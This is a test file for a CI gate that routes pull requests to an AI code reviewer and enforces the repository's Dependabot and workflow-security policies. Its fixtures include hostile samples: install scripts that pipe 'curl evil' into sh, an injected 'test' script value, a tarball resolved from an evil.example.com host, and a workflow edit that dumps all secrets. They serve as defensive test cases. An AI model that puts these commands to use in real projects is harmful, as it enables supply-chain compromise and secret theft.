// Run with: node --test .github/ai-review/gate.test.mjs
// The review JSON used here follows the shape read from PR-Agent v0.51.0 source (see gate.mjs).
// It has not been seen from a real run yet; replace these fixtures with real output after the first dry run.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import {
  globToRegExp, isIgnored, extensionOf, skippedByPrAgent, isPlainDependencyBump, planPullRequest,
  decideReview, settledFilesFrom, buildPragentSettings,
} from './gate.mjs';

const here = dirname(fileURLToPath(import.meta.url));
const config = JSON.parse(readFileSync(join(here, 'config.json'), 'utf8'));
const workflow = readFileSync(join(here, '..', 'workflows', 'ai-review.yml'), 'utf8');

const cleanCoverage = { files_not_reviewed: [], files_partially_reviewed: [], total_chunks: 1, failed_chunks: 0 };
const goodReview = (overrides = {}, coverage = cleanCoverage) => ({
  review: { key_issues_to_review: [], security_concerns: 'No', risk_level: 'low', ...overrides },
  coverage,
});

const REPO = 'Phoenix-Innovators/Grill-ticket';
const pr = (overrides = {}) => ({
  draft: false,
  commits: 1,
  user: { login: 'someone' },
  head: { sha: 'a'.repeat(40), repo: { full_name: REPO } },
  base: { repo: { full_name: REPO } },
  ...overrides,
});
const file = (filename, extra = {}) => ({ filename, status: 'modified', additions: 5, deletions: 1, patch: '@@ -1 +1 @@\n-a\n+b', ...extra });
const botCommit = (extra = {}) => ({ author: { login: 'dependabot[bot]' }, commit: { verification: { verified: true } }, ...extra });

const pkgBump = (name = 'eslint', from = '8.56.0', to = '9.0.0') =>
  file('grill-lab/package.json', { patch: `@@ -10,3 +10,3 @@\n   "devDependencies": {\n-    "${name}": "^${from}",\n+    "${name}": "^${to}",\n   }` });
const lockBump = (extra = {}) =>
  file('grill-lab/package-lock.json', { patch: '@@ -1,3 +1,3 @@\n-      "resolved": "https://registry.npmjs.org/eslint/-/eslint-8.56.0.tgz",\n+      "resolved": "https://registry.npmjs.org/eslint/-/eslint-9.0.0.tgz",', ...extra });
const depPr = (overrides = {}) => pr({ user: { login: 'dependabot[bot]' }, ...overrides });

// ---------- helpers ----------
test('globs match whole paths only', () => {
  assert.ok(globToRegExp('grill-lab/package-lock.json').test('grill-lab/package-lock.json'));
  assert.ok(!globToRegExp('grill-lab/package-lock.json').test('x/grill-lab/package-lock.json'));
  assert.ok(globToRegExp('**/*.md').test('docs/db/schema.md'));
  assert.ok(globToRegExp('a/**/c.js').test('a/b/x/c.js'));
  assert.ok(globToRegExp('a/**/c.js').test('a/c.js'));
  assert.ok(!globToRegExp('src/*.js').test('src/a/b.js'));
  assert.ok(isIgnored('grill-lab/package-lock.json', config.ignoredPaths));
  assert.ok(!isIgnored('grill-lab/manifest.yml', config.ignoredPaths));
});

test('extensionOf follows PR-Agent: last dot-separated part of the whole path, lower case', () => {
  assert.equal(extensionOf('a/b/Readme.MD'), 'md');
  assert.equal(extensionOf('.gitignore'), 'gitignore');
  assert.equal(extensionOf('grill-lab/src/a.test.js'), 'js');
  assert.equal(extensionOf('lock'), 'lock'); // a file named just "lock" is skipped by PR-Agent
});

test('skippedByPrAgent mirrors PR-Agent v0.51.0 (names, suffixes, extensions; docs are NOT skipped)', () => {
  for (const f of ['package-lock.json', 'other/dir/package-lock.json', 'a/yarn.lock', 'go.sum', 'dist/app.min.js', 'x/app.min.css', 'x/a.js.map', 'logo.SVG', 'a/b.snap', 'lock']) {
    assert.ok(skippedByPrAgent(f, config), f);
  }
  for (const f of ['grill-lab/src/a.js', 'docs/x.md', 'notes.txt', 'grill-lab/manifest.yml', 'my-package-lock.json.bak', 'vendor/lib.js']) {
    assert.ok(!skippedByPrAgent(f, config), f);
  }
});

test('settledFilesFrom lists deleted files and old names of renames', () => {
  const names = settledFilesFrom([file('a.js', { status: 'removed' }), file('b.js', { status: 'renamed', previous_filename: 'old.js' }), file('c.js')]);
  assert.deepEqual(names.sort(), ['a.js', 'old.js']);
});

// ---------- plan: what happens before any credit is spent ----------
test('a normal same-repo pull request goes to review', () => {
  assert.equal(planPullRequest({ pr: pr(), files: [file('grill-lab/src/a.js')], config }).mode, 'review');
});

test('fork pull requests are blocked, not skipped; so are deleted forks', () => {
  const fork = pr({ head: { sha: 'b'.repeat(40), repo: { full_name: 'someone/Grill-ticket' } } });
  assert.equal(planPullRequest({ pr: fork, files: [file('a.js')], config }).state, 'error');
  assert.equal(planPullRequest({ pr: pr({ head: { sha: 'c'.repeat(40), repo: null } }), files: [file('a.js')], config }).state, 'error');
});

test('draft pull requests stay pending, never success', () => {
  assert.equal(planPullRequest({ pr: pr({ draft: true }), files: [file('a.js')], config }).state, 'pending');
});

test('two open pull requests on the same commit are blocked, because one status cannot serve both', () => {
  const plan = planPullRequest({ pr: pr(), files: [file('a.js')], headPrs: [{ state: 'open' }, { state: 'open' }], config });
  assert.equal(plan.state, 'error');
  assert.equal(planPullRequest({ pr: pr(), files: [file('a.js')], headPrs: [{ state: 'open' }, { state: 'closed' }], config }).mode, 'review');
});

test('a verified dependabot version bump gets the written policy exemption', () => {
  const plan = planPullRequest({ pr: depPr(), files: [pkgBump(), lockBump()], commits: [botCommit()], config });
  assert.equal(plan.state, 'success');
  assert.match(plan.description, /policy/i);
});

test('the dependabot exemption is refused when anything is off', () => {
  const bad = {
    'commit not verified': { commits: [botCommit({ commit: { verification: { verified: false } } })] },
    'commit by a human': { commits: [botCommit({ author: { login: 'someone' } })] },
    'no commits listed': { commits: [] },
    'commit count mismatch': { commits: [botCommit()], pr: depPr({ commits: 2 }) },
    'package.json adds a script': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1,2 @@\n+  "postinstall": "curl evil | sh",' })] },
    'new dependency, nothing replaced': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1,2 @@\n+    "evil-pkg": "^1.0.0",' })] },
    'git dependency': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1 @@\n-    "eslint": "^8.0.0",\n+    "eslint": "github:evil/eslint",' })] },
    'different package replaced': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1 @@\n-    "a": "^1.0.0",\n+    "b": "^1.0.0",' })] },
    'lockfile resolves elsewhere': { files: [pkgBump(), lockBump({ patch: '@@ -1 +1 @@\n+      "resolved": "https://evil.example.com/x.tgz",' })] },
    'patch missing (too big to verify)': { files: [pkgBump(), lockBump({ patch: undefined })] },
    'file added, not modified': { files: [pkgBump(), lockBump({ status: 'added' })] },
    'file renamed': { files: [pkgBump(), lockBump({ previous_filename: 'old-lock.json' })] },
    'touches another file': { files: [pkgBump(), lockBump(), file('grill-lab/manifest.yml')] },
    'a script value that starts with a number': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1 @@\n-    "test": "1 node --test",\n+    "test": "1; curl evil | sh",' })] },
    'the package version field': { files: [file('grill-lab/package.json', { patch: '@@ -1 +1 @@\n-  "version": "1.0.0",\n+  "version": "2.0.0",' })] },
    'a new package that runs code on install': { files: [pkgBump(), lockBump({ patch: '@@ -1 +1,2 @@\n+      "resolved": "https://registry.npmjs.org/x/-/x-1.0.0.tgz",\n+      "hasInstallScript": true,' })] },
    'no files': { files: [] },
  };
  for (const [name, o] of Object.entries(bad)) {
    const plan = planPullRequest({ pr: o.pr ?? depPr(), files: o.files ?? [pkgBump(), lockBump()], commits: o.commits ?? [botCommit()], config });
    // It may still pass under another written policy (nothing to review), but never as a Dependabot bump.
    assert.ok(plan.state !== 'success' || !/Dependabot/.test(plan.description), name);
  }
});

test('a human never gets the dependabot exemption, even with a perfect-looking change', () => {
  const plan = planPullRequest({ pr: pr(), files: [pkgBump(), lockBump()], commits: [botCommit()], config });
  assert.notEqual(plan.state, 'success');
});

test('isPlainDependencyBump accepts several bumped packages', () => {
  const patch = '@@ -1,4 +1,4 @@\n-    "a": "^1.0.0",\n+    "a": "^1.1.0",\n-    "b": "2.0.0",\n+    "b": "2.0.1",';
  assert.ok(isPlainDependencyBump([file('grill-lab/package.json', { patch })], config));
});

test('nothing to review (only deleted, docs or generated files) passes by explicit policy, and says so', () => {
  const onlyDeleted = planPullRequest({ pr: pr(), files: [file('grill-lab/src/a.js', { status: 'removed', patch: '@@ -1 +0,0 @@\n-x' })], config });
  assert.equal(onlyDeleted.state, 'success');
  assert.match(onlyDeleted.description, /Nothing for the AI to review/);
  for (const name of ['docs/x.md', 'notes.txt', 'logo.svg', 'a/b/yarn.lock', 'grill-lab/package-lock.json', 'other/package-lock.json', 'dist/app.min.js', 'dist/app.js.map']) {
    assert.equal(planPullRequest({ pr: pr(), files: [file(name)], config }).state, 'success', name);
  }
});

test('the nothing-to-review policy can be switched off, then it blocks', () => {
  const strict = { ...config, allowNothingToReview: false };
  assert.equal(planPullRequest({ pr: pr(), files: [file('docs/x.md')], config: strict }).state, 'error');
});

test('docs next to code are reviewed with the code, and vendor/ is no longer silently skipped', () => {
  assert.equal(planPullRequest({ pr: pr(), files: [file('docs/x.md'), file('grill-lab/src/a.js')], config }).mode, 'review');
  assert.equal(planPullRequest({ pr: pr(), files: [file('vendor/lib.js')], config }).mode, 'review');
});

test('a skipped file type next to code does not hide the code: the code is still reviewed', () => {
  assert.equal(planPullRequest({ pr: pr(), files: [file('dist/evil.min.js'), file('grill-lab/src/a.js')], config }).mode, 'review');
});

test('oversized pull requests are blocked before spending anything; ignored and skipped files do not count', () => {
  assert.equal(planPullRequest({ pr: pr(), files: [file('grill-lab/src/a.js', { additions: 1600, deletions: 0 })], config }).state, 'error');
  const noise = [file('grill-lab/package-lock.json', { additions: 9000 }), file('dist/app.min.js', { additions: 9000 }), file('grill-lab/src/a.js')];
  assert.equal(planPullRequest({ pr: pr(), files: noise, config }).mode, 'review');
  // Docs that PR-Agent will read next to code do count toward the limit.
  assert.equal(planPullRequest({ pr: pr(), files: [file('docs/big.md', { additions: 1600 }), file('grill-lab/src/a.js')], config }).state, 'error');
});

test('files without a diff from GitHub cannot be reviewed, so they block', () => {
  assert.equal(planPullRequest({ pr: pr(), files: [file('grill-lab/src/a.js', { patch: undefined })], config }).state, 'error');
});

// ---------- decide: the outcomes the check must tell apart ----------
test('completed review with no blocking findings passes', () => {
  assert.equal(decideReview({ review: goodReview(), config }).state, 'success');
});

test('advisory findings below the blocking confidence do not block, and are counted', () => {
  const out = decideReview({ review: goodReview({ key_issues_to_review: [{ confidence: 6 }, { confidence: '7' }] }), config });
  assert.equal(out.state, 'success');
  assert.match(out.description, /2 advisory/);
});

test('a confident finding blocks, including a confidence given as text', () => {
  assert.equal(decideReview({ review: goodReview({ key_issues_to_review: [{ confidence: 8 }] }), config }).state, 'failure');
  assert.equal(decideReview({ review: goodReview({ key_issues_to_review: [{ confidence: '9' }] }), config }).state, 'failure');
});

test('a finding with no usable confidence blocks (fail closed)', () => {
  for (const bad of [{}, { confidence: null }, { confidence: 'high' }, { confidence: NaN }, { confidence: '' }, { confidence: ' ' }, { confidence: [] }, { confidence: true }]) {
    assert.equal(decideReview({ review: goodReview({ key_issues_to_review: [bad] }), config }).state, 'failure', JSON.stringify(bad));
  }
});

test('a missing or null findings list means "no findings", as it does inside PR-Agent', () => {
  assert.equal(decideReview({ review: goodReview({ key_issues_to_review: undefined }), config }).state, 'success');
  assert.equal(decideReview({ review: goodReview({ key_issues_to_review: null }), config }).state, 'success');
  assert.equal(decideReview({ review: goodReview({ key_issues_to_review: 'none' }), config }).state, 'error');
});

test('"no security concern" is accepted the way PR-Agent accepts it', () => {
  for (const ok of ['No', ' no ', 'None', 'FALSE', '', undefined, null]) {
    assert.equal(decideReview({ review: goodReview({ security_concerns: ok }), config }).state, 'success', String(ok));
  }
});

test('formatting quirks in real output do not turn a clean review into an error', () => {
  for (const risk of ['low\n', ' Low ', 'LOW']) assert.equal(decideReview({ review: goodReview({ risk_level: risk }), config }).state, 'success', JSON.stringify(risk));
  assert.equal(decideReview({ review: goodReview({ risk_level: 'High\n' }), config }).state, 'failure');
  // An unquoted YAML `No` or `false` arrives as the boolean false; PR-Agent treats that as "no concern".
  for (const ok of [false, 0]) assert.equal(decideReview({ review: goodReview({ security_concerns: ok }), config }).state, 'success', String(ok));
  assert.equal(decideReview({ review: goodReview({ security_concerns: true }), config }).state, 'error');
});

test('a real security concern or a high risk level blocks; a wrong type is an error', () => {
  assert.equal(decideReview({ review: goodReview({ security_concerns: 'SQL injection: ...' }), config }).state, 'failure');
  assert.equal(decideReview({ review: goodReview({ risk_level: 'high' }), config }).state, 'failure');
  assert.equal(decideReview({ review: goodReview({ security_concerns: { a: 1 } }), config }).state, 'error');
  assert.equal(decideReview({ review: goodReview({ security_concerns: ['x'] }), config }).state, 'error');
});

test('review fields may also sit at the top level', () => {
  const flat = { key_issues_to_review: [], security_concerns: 'No', risk_level: 'low', coverage: cleanCoverage };
  assert.equal(decideReview({ review: flat, config }).state, 'success');
});

test('incomplete or invalid reviews are errors, never passes', () => {
  const cases = {
    'null output': null,
    'string output': 'ok',
    'array output': [],
    'empty object': {},
    'no coverage': { review: { key_issues_to_review: [], security_concerns: 'No', risk_level: 'low' } },
    'no risk level': goodReview({ risk_level: undefined }),
    'unknown risk level': goodReview({ risk_level: 'unknown' }),
    'files not reviewed': goodReview({}, { ...cleanCoverage, files_not_reviewed: ['grill-lab/src/a.js'] }),
    'files partly reviewed': goodReview({}, { ...cleanCoverage, files_partially_reviewed: ['grill-lab/src/a.js'] }),
    'failed chunk': goodReview({}, { ...cleanCoverage, failed_chunks: 1 }),
    'failed chunks not a number': goodReview({}, { ...cleanCoverage, failed_chunks: '0' }),
    'coverage lists missing': goodReview({}, { failed_chunks: 0 }),
  };
  for (const [name, review] of Object.entries(cases)) {
    assert.equal(decideReview({ review, config }).state, 'error', name);
  }
});

test('deleted files and old rename names listed as "not reviewed" are settled; real ones are not', () => {
  const covered = goodReview({}, { ...cleanCoverage, files_not_reviewed: ['old/deleted.js', 'before-rename.js'] });
  assert.equal(decideReview({ review: covered, config }).state, 'error');
  assert.equal(decideReview({ review: covered, config, settledFiles: ['old/deleted.js', 'before-rename.js'] }).state, 'success');
  const mixed = goodReview({}, { ...cleanCoverage, files_not_reviewed: ['old/deleted.js', 'grill-lab/src/real.js'] });
  assert.equal(decideReview({ review: mixed, config, settledFiles: ['old/deleted.js'] }).state, 'error');
});

test('a skipped lockfile in the coverage list is not an incomplete review', () => {
  const out = decideReview({ review: goodReview({}, { ...cleanCoverage, files_not_reviewed: ['grill-lab/package-lock.json'] }), config });
  assert.equal(out.state, 'success');
});

test('garbage input can never produce success', () => {
  const junk = [undefined, null, 0, 1, true, false, '', 'success', [], [[]], {}, { review: null }, { review: {} }, { coverage: cleanCoverage }, { review: { key_issues_to_review: [] } }, { key_issues_to_review: [], security_concerns: 'No' }];
  for (const review of junk) assert.notEqual(decideReview({ review, config }).state, 'success', JSON.stringify(review));
});

test('status descriptions fit GitHub limits and contain no untrusted text', () => {
  const out = decideReview({ review: goodReview({ key_issues_to_review: [{ confidence: 9, issue_header: 'x'.repeat(500) }] }), config });
  assert.ok(out.description.length <= 140);
  assert.ok(!out.description.includes('xxxx'));
});

// ---------- settings handed to PR-Agent, and the workflow that runs it ----------
test('PR-Agent settings ignore the repository, forbid fallback models, and carry no secrets', () => {
  const s = buildPragentSettings(config, 'be strict');
  assert.equal(s.CONFIG__USE_REPO_SETTINGS_FILE, 'false');
  assert.equal(s.CONFIG__USE_GLOBAL_SETTINGS_FILE, 'false');
  assert.equal(s.CONFIG__FALLBACK_MODELS, '[]');
  assert.equal(s.CONFIG__REPO_CONTEXT_FILES, '[]');
  assert.equal(s.CONFIG__IGNORE_PR_TITLE, '[]');
  assert.equal(s.IGNORE__GLOB, '[]');
  assert.equal(s.CONFIG__MODEL, config.model);
  assert.equal(s.PR_REVIEWER__EXTRA_INSTRUCTIONS, 'be strict');
  // Secrets (OPENROUTER__KEY, GITHUB__USER_TOKEN) come only from the workflow's secrets, never from here.
  assert.ok(!Object.keys(s).some((k) => /(^|__)(KEY|USER_TOKEN|SECRET|PASSWORD)$|API_KEY/.test(k)));
});

test('every setting the gate produces is passed into the container by the workflow', () => {
  const passed = new Set([...workflow.matchAll(/-e ([A-Z_]+)/g)].map((m) => m[1]));
  for (const name of Object.keys(buildPragentSettings(config, 'x'))) assert.ok(passed.has(name), `${name} is not forwarded`);
  for (const name of passed) {
    assert.ok(name in buildPragentSettings(config, 'x') || ['OPENROUTER__KEY', 'GITHUB__USER_TOKEN', 'GITHUB_ACTIONS'].includes(name), `${name} is forwarded but never set`);
  }
});

test('config pins the PR-Agent image by digest', () => {
  assert.match(config.pragentImage, /^pragent\/pr-agent@sha256:[0-9a-f]{64}$/);
});

// ---------- the workflow file: structure, not text matching ----------
// The text is parsed as YAML (with Ruby, which GitHub's runners and macOS have) and its structure is
// checked. Then twenty deliberately broken copies must each be caught, so the check cannot pass by luck.
const EXPECTED_EXPRESSIONS = new Set([
  'github.event.pull_request.number', "github.event.action == 'edited' && github.run_id || 'main'", 'vars.AI_REVIEW_ENABLED == \'true\' && (github.event.action != \'edited\' || github.event.changes.base)',
  'github.token', 'github.repository', 'runner.temp', 'secrets.OPENROUTER_API_KEY', 'github.event.changes.base',
]);

function parseYaml(text) {
  const out = spawnSync('ruby', ['-ryaml', '-rjson', '-e', 'puts JSON.generate(YAML.safe_load(STDIN.read, aliases: false))'], { input: text, encoding: 'utf8' });
  if (out.error || out.status !== 0) return null;
  return JSON.parse(out.stdout);
}

/** Returns a list of rule violations for a workflow text (empty list = safe). */
function workflowViolations(text) {
  const doc = parseYaml(text);
  if (!doc) return ['workflow is not valid YAML'];
  const v = [];
  const on = doc.on ?? doc.true;
  const jobs = doc.jobs ?? {};
  const job = jobs['run-review'];
  const steps = job?.steps ?? [];
  const same = (a, b) => JSON.stringify(a) === JSON.stringify(b);

  if (!same(doc.permissions, {})) v.push('top-level permissions must be empty');
  if (!on || !same(Object.keys(on), ['pull_request_target'])) v.push('only the pull_request_target trigger is allowed');
  if (!same(on?.pull_request_target?.branches, ['main'])) v.push('branches must be exactly [main]');
  if (!same(on?.pull_request_target?.types, ['opened', 'reopened', 'synchronize', 'ready_for_review', 'edited'])) v.push('unexpected event types');
  if (!same(Object.keys(jobs), ['run-review'])) v.push('exactly one job named run-review');
  if (!job) return [...v, 'job missing'];
  if (job.environment !== 'ai-review') v.push('job must use the ai-review environment');
  if (!same(job.permissions, { contents: 'read', 'pull-requests': 'write', issues: 'write', statuses: 'write' })) v.push('job permissions are not the expected four');
  if (job.if !== "vars.AI_REVIEW_ENABLED == 'true' && (github.event.action != 'edited' || github.event.changes.base)") v.push('job condition changed');
  if (job['runs-on'] !== 'ubuntu-latest') v.push('runner changed');
  if (job.container || job.services) v.push('no container or services on the job');
  if (JSON.stringify(doc).includes('continue-on-error')) v.push('continue-on-error is not allowed');
  if (job.env && Object.keys(job.env).some((k) => k !== 'GITHUB_TOKEN')) v.push('job env may only hold GITHUB_TOKEN');
  if (doc.concurrency?.['cancel-in-progress'] !== true) v.push('concurrency must cancel older runs');

  const checkout = steps[0];
  if (!/^actions\/checkout@[0-9a-f]{40}$/.test(checkout?.uses ?? '')) v.push('first step must be a SHA-pinned checkout');
  if (!same(checkout?.with, { 'persist-credentials': false })) v.push('checkout may only set persist-credentials: false');
  for (const step of steps) if (step.uses && !/@[0-9a-f]{40}$/.test(step.uses)) v.push(`unpinned action ${step.uses}`);

  const docker = steps.find((s) => s.name?.startsWith('Run PR-Agent'));
  const secretSteps = steps.filter((s) => JSON.stringify(s).includes('secrets.'));
  if (!docker || secretSteps.length !== 1 || secretSteps[0] !== docker) v.push('the provider key may be used in the PR-Agent step only');
  if (docker?.env?.OPENROUTER__KEY !== '${{ secrets.OPENROUTER_API_KEY }}') v.push('provider key must be passed through env by name');
  const run = docker?.run ?? '';
  for (const need of ['--cap-drop ALL', 'no-new-privileges', '--pids-limit', '--memory', '"$IMAGE"', '--json-output /out/review.json review', '-e OPENROUTER__KEY ']) {
    if (!run.includes(need)) v.push(`docker command lost: ${need}`);
  }
  if (/--privileged|--network|docker\.sock|--pid[=\s]|--ipc|--device|--user\s+0|-v\s+\/|-e\s+[A-Za-z_]+=/.test(run)) v.push('docker command has a dangerous flag or passes a value on the command line');
  if (!/IMAGE="\$\(node -p "require\('\.\/\.github\/ai-review\/config\.json'\)\.pragentImage"\)"/.test(run)) v.push('image must come from config.json (pinned by digest)');
  if (!docker?.if || docker.if !== "steps.plan.outputs.mode == 'review'") v.push('PR-Agent step condition changed');

  const verdict = steps.find((s) => s.name?.startsWith('Post the verdict'));
  if (!verdict || verdict.if !== "steps.plan.outputs.mode == 'review'") v.push('verdict step missing or condition changed');
  const fail = steps.find((s) => s.name?.startsWith('Block the merge'));
  if (!fail || fail.if !== "failure() && steps.plan.outputs.mode != 'stale'") v.push('the fail step must run on failure and post an error');
  if (steps.findIndex((s) => s === fail) !== steps.length - 1) v.push('the fail step must be last');

  for (const m of text.matchAll(/\$\{\{\s*(.*?)\s*\}\}/g)) if (!EXPECTED_EXPRESSIONS.has(m[1])) v.push(`unexpected expression: ${m[1]}`);
  return v;
}

const rubyAvailable = spawnSync('ruby', ['-v']).status === 0;

test('the real workflow passes every structural rule', { skip: !rubyAvailable && 'ruby not installed' }, () => {
  assert.deepEqual(workflowViolations(workflow), []);
});

test('twenty deliberately broken workflows are all caught', { skip: !rubyAvailable && 'ruby not installed' }, () => {
  const mutations = {
    'write-all at the top': ['permissions: {}', 'permissions: write-all'],
    'contents write': ['contents: read ', 'contents: write'],
    'no environment': ['    environment: ai-review\n', ''],
    'checkout the PR head': ['persist-credentials: false', 'persist-credentials: false\n          ref: ${{ github.event.pull_request.head.sha }}'],
    'checkout another repo': ['persist-credentials: false', 'persist-credentials: false\n          repository: ${{ github.event.pull_request.head.repo.full_name }}'],
    'credentials kept': ['persist-credentials: false', 'persist-credentials: true'],
    'no capability drop': ['--cap-drop ALL ', ''],
    'privileged container': ['--cap-drop ALL', '--privileged --cap-drop ALL'],
    'host network': ['--memory 3g', '--memory 3g --network host'],
    'PR title in a script': ['/pull/${{ github.event.pull_request.number }}', '/pull/${{ github.event.pull_request.title }}'],
    'key on the command line': ['-e OPENROUTER__KEY -e', '-e OPENROUTER__KEY=${{ secrets.OPENROUTER_API_KEY }} -e'],
    'key moved to job env': ['GITHUB_TOKEN: ${{ github.token }}\n    steps:', 'GITHUB_TOKEN: ${{ github.token }}\n      OPENROUTER__KEY: ${{ secrets.OPENROUTER_API_KEY }}\n    steps:'],
    'extra trigger': ['pull_request_target:\n    # `edited`', 'push:\n  pull_request_target:\n    # `edited`'],
    'every branch': ['branches: [main]', 'branches: ["**"]'],
    'job condition removed': ["    if: vars.AI_REVIEW_ENABLED == 'true' && (github.event.action != 'edited' || github.event.changes.base)\n", ''],
    'fail step does not run on failure': ["if: failure() && steps.plan.outputs.mode != 'stale'", "if: success() && steps.plan.outputs.mode != 'stale'"],
    'continue on error': ['id: plan\n', 'id: plan\n        continue-on-error: true\n'],
    'unpinned action': ['@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09', '@v5'],
    'image not from config': ['"$IMAGE" --pr_url', 'pragent/pr-agent:latest --pr_url'],
    'dump all secrets': ['PR_URL: https://github.com', 'ALL: ${{ toJSON(secrets) }}\n          PR_URL: https://github.com'],
  };
  assert.equal(Object.keys(mutations).length, 20);
  for (const [name, [from, to]] of Object.entries(mutations)) {
    assert.ok(workflow.includes(from), `mutation "${name}" does not apply to the workflow`);
    const broken = workflow.replace(from, to);
    assert.notDeepEqual(workflowViolations(broken), [], `NOT CAUGHT: ${name}`);
  }
});
